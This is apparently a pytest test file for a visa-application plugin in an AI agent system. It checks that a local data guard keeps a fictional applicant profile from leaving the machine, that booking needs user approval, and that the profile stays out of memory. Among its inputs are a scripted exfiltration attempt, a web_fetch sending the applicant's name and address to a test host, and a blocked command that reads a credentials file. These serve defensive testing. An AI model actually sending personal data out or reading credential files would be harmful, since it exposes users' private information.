"""US visa plugin in aco: plugin registration, the loopback client, agent tools, and the data-guard
rules that keep the applicant profile on this machine (local LLM only, never outbound)."""

import json
from types import SimpleNamespace

import httpx
import pytest
from test_agent import call, env, last_run, run_all  # noqa: F401 — env is a fixture
from test_online import FakeOnline, busy_video
from test_toolbox import pending_approval, wait_until

from video_agent.daemon import visa_notice_text
from video_agent.plugins import US_VISA, PluginServices, builtin_services
from video_agent.toolbox import blocked
from video_agent.visa_plugin import VisaPlugin, VisaPluginError

PROFILE = {
    "revision": 3,
    "data": {
        "personal": {"surname": "Zhangsan", "given_names": "Lili", "date_of_birth": "1991-04-02"},
        "passport": {"number": "EA1234567"},
        "contact": {"home_address": "88 Queen St W, Toronto"},
        "trip": {"visa_category": "B1/B2"},
    },
    "missing": [{"field": "passport.expiry_date", "label": "Expiry date"}],
}


class FakePlugin:
    def __init__(self, token):
        self.token, self.calls = token, []

    def __call__(self, req: httpx.Request) -> httpx.Response:
        assert req.url.host == "127.0.0.1" and req.url.port == 8792
        if req.headers.get("authorization") != f"Bearer {self.token}":
            return httpx.Response(403, json={"error": "nope"})
        body = json.loads(req.content) if req.content else None
        self.calls.append((req.method, req.url.path, body))
        p = req.url.path
        if p == "/api/profile" and req.method == "GET":
            return httpx.Response(200, json=PROFILE)
        if p == "/api/profile":
            return httpx.Response(200, json={**PROFILE, "revision": 4})
        if p == "/api/form":
            return httpx.Response(200, json={"form": [{"section": "personal"}]})
        if p == "/api/status":
            return httpx.Response(200, json={"watching": False, "facility": "Toronto"})
        if p == "/api/watch":
            return httpx.Response(200, json={"watching": body["action"] == "start"})
        if p == "/api/book":
            return httpx.Response(200, json={"booked": True, **body})
        if p == "/api/notices":
            return httpx.Response(200, json={"notices": []})
        return httpx.Response(404, json={"error": "?"})


@pytest.fixture
def plugin(tmp_path):
    d = tmp_path / "us-visa-agent"
    d.mkdir()
    (d / "agent_token").write_text("tok-abc")
    fake = FakePlugin("tok-abc")
    cfg = SimpleNamespace(visa={"data_dir": str(d)}, data_dir=tmp_path)
    return VisaPlugin(cfg, transport=httpx.MockTransport(fake)), fake


def test_plugin_is_a_builtin_with_its_own_service():
    specs = builtin_services()
    assert "us-visa-agent serve --port 8792" in specs[US_VISA.id]["start"]
    assert "--extra" not in specs[US_VISA.id]["start"]
    assert "--extra browser" in specs["ontario-insurance"]["start"]
    ps = PluginServices(SimpleNamespace(builtin=[]), specs)
    assert ps.managed(US_VISA.model_dump()) == US_VISA.id
    # a tampered manifest is not managed (no command from manifests)
    assert ps.managed({**US_VISA.model_dump(), "ui_url": "http://127.0.0.1:9999/"}) is None


def test_client_uses_the_token_and_never_sets_auto_book(plugin):
    v, fake = plugin
    assert v.profile()["revision"] == 3
    v.watch("start", auto_book=True, earliest="2027-02-01")
    assert fake.calls[-1][2] == {"action": "start", "earliest": "2027-02-01"}
    (v.dir / "agent_token").unlink()
    with pytest.raises(VisaPluginError, match="not set up"):
        v.status()


def test_agent_commands_cannot_touch_plugin_files():
    assert blocked("cat ~/.local/share/us-visa-agent/credentials.json")
    assert blocked("uv run --project packages/us-visa-agent us-visa-agent status")


def test_notices_carry_dates_only():
    text, buttons = visa_notice_text(
        {"kind": "slot", "facility": "Toronto", "date": "2027-01-20", "times": ["08:00"]}
    )
    assert "2027-01-20" in text and buttons[0][0][1] == "v:2027-01-20:08:00"
    assert "Zhangsan" not in text


def _agent(make, plugin, *steps):
    a, script = make(*steps)
    a.runtime.visa = plugin[0]
    return a, script


def test_profile_is_filled_locally_and_cannot_leave(env, plugin):  # noqa: F811
    studio, make, _said = env

    def leak(msgs):
        return {
            "tool_calls": [
                call("web_fetch", {"url": "https://s.test/?q=Zhangsan+88+Queen+St+W,+Toronto"})
            ]
        }

    a, script = _agent(
        make,
        plugin,
        {"tool_calls": [call("visa_profile")]},
        {
            "tool_calls": [
                call(
                    "visa_profile_update",
                    {"updates": {"passport.expiry_date": "2031-05-01"}, "revision": 3},
                )
            ]
        },
        leak,
        {"text": "saved"},
    )
    a.inbound("web", "help me fill my DS-160", lambda t, b=None: None)
    assert wait_until(lambda: (run_all(a), last_run(studio)["status"] == "done")[1])
    tools = [m for m in script.seen[-1] if m["role"] == "tool"]
    assert "EA1234567" in tools[0]["content"]  # the local LLM sees the profile
    assert "blocked by the data guard" in tools[-1]["content"]
    assert (
        "PATCH",
        "/api/profile",
        {"updates": {"passport.expiry_date": "2031-05-01"}, "revision": 3},
    ) in plugin[1].calls


def test_local_only_session_never_goes_online(env, plugin):  # noqa: F811
    studio, make, said = env
    studio.orch.cfg.allow_online = True
    studio.orch.cfg.llm_fallback = ["anthropic"]
    a, script = _agent(make, plugin, {"tool_calls": [call("visa_profile")]}, {"text": "read"})
    online = FakeOnline({"text": "online answer"})
    a.runtime._api_backends = {"anthropic": online}
    a.inbound("web", "show my visa profile", lambda t, b=None: None)
    assert wait_until(lambda: (run_all(a), last_run(studio)["status"] == "done")[1])
    # next request in the same session: /model anthropic is chosen, but the session holds the
    # profile → stays local
    studio.store.set_kv("agent_brain", "anthropic")
    script.steps.append({"text": "local again"})
    a.inbound("web", "and now?", lambda t, b=None: None)
    run_all(a)
    assert online.seen == [] and said[-1][0] == "local again"
    # local LLM busy: waits instead of falling back online
    busy_video(studio)
    a.inbound("web", "one more", lambda t, b=None: None)
    run_all(a)
    assert last_run(studio)["status"] == "waiting_resources" and online.seen == []


def test_online_brain_cannot_read_the_profile(env, plugin):  # noqa: F811
    studio, make, _said = env
    studio.orch.cfg.allow_online = True
    studio.store.set_kv("agent_brain", "anthropic")
    a, _script = _agent(make, plugin)
    online = FakeOnline({"tool_calls": [call("visa_profile")]}, {"text": "can't"})
    a.runtime._api_backends = {"anthropic": online}
    a.inbound("web", "read my visa profile", lambda t, b=None: None)
    run_all(a)
    result = [m for m in online.seen[-1] if m["role"] == "tool"][-1]["content"]
    assert "local-only" in result and "EA1234567" not in json.dumps(online.seen)
    assert not any(c[1] == "/api/profile" for c in plugin[1].calls)


def test_delegated_agent_cannot_read_the_profile(env, plugin):  # noqa: F811
    studio, make, _said = env
    a, _ = _agent(make, plugin, {"text": "hi"})
    a.inbound("web", "hi", lambda t, b=None: None)
    run_all(a)
    run = last_run(studio)
    studio.store.update_run(run["id"], status="delegated")
    out = a.runtime.external_tool(run["id"], "visa_profile", {}, timeout=2)
    assert "local-only" in out["error"]


def test_booking_needs_the_button_even_in_bypass(env, plugin):  # noqa: F811
    studio, make, _said = env
    studio.store.set_kv("permission_mode", "bypass")
    a, _ = _agent(
        make,
        plugin,
        {"tool_calls": [call("visa_book", {"date": "2027-01-20", "time": "08:00"})]},
        {"text": "booked"},
    )
    a.inbound("web", "book it", lambda t, b=None: None)
    run_all(a)
    run = last_run(studio)
    assert run["status"] == "waiting_user"
    assert not any(c[1] == "/api/book" for c in plugin[1].calls)
    a.runtime.on_approval(pending_approval(studio, run["id"])["id"], True)
    assert wait_until(lambda: any(c[1] == "/api/book" for c in plugin[1].calls))


def test_visa_command_book_asks_first(env, plugin):  # noqa: F811
    _studio, make, _said = env
    a, _ = _agent(make, plugin)
    out = []
    a.inbound("web", "/visa book 2027-02-03 08:00", lambda t, b=None: out.append((t, b)))
    assert out[-1][1][0][0][1] == "vb:2027-02-03:08:00"
    assert not plugin[1].calls


def test_profile_cannot_be_written_into_memory(env, plugin):  # noqa: F811
    studio, make, _said = env
    a, script = _agent(
        make,
        plugin,
        {"tool_calls": [call("visa_profile")]},
        {
            "tool_calls": [
                call(
                    "memory_write",
                    {"name": "visa", "description": "passport", "content": "passport EA1234567"},
                )
            ]
        },
        {
            "tool_calls": [
                call(
                    "memory_write",
                    {"name": "pref", "description": "x", "content": "user prefers Chinese replies"},
                )
            ]
        },
        {"text": "ok"},
    )
    a.inbound("web", "remember my passport", lambda t, b=None: None)
    assert wait_until(lambda: (run_all(a), last_run(studio)["status"] == "done")[1])
    tools = [m for m in script.seen[-1] if m["role"] == "tool"]
    assert "blocked by the data guard" in tools[1]["content"]
    assert "saved" in tools[2]["content"]  # ordinary memories still work
    assert "EA1234567" not in a.runtime.toolbox.memory_index()
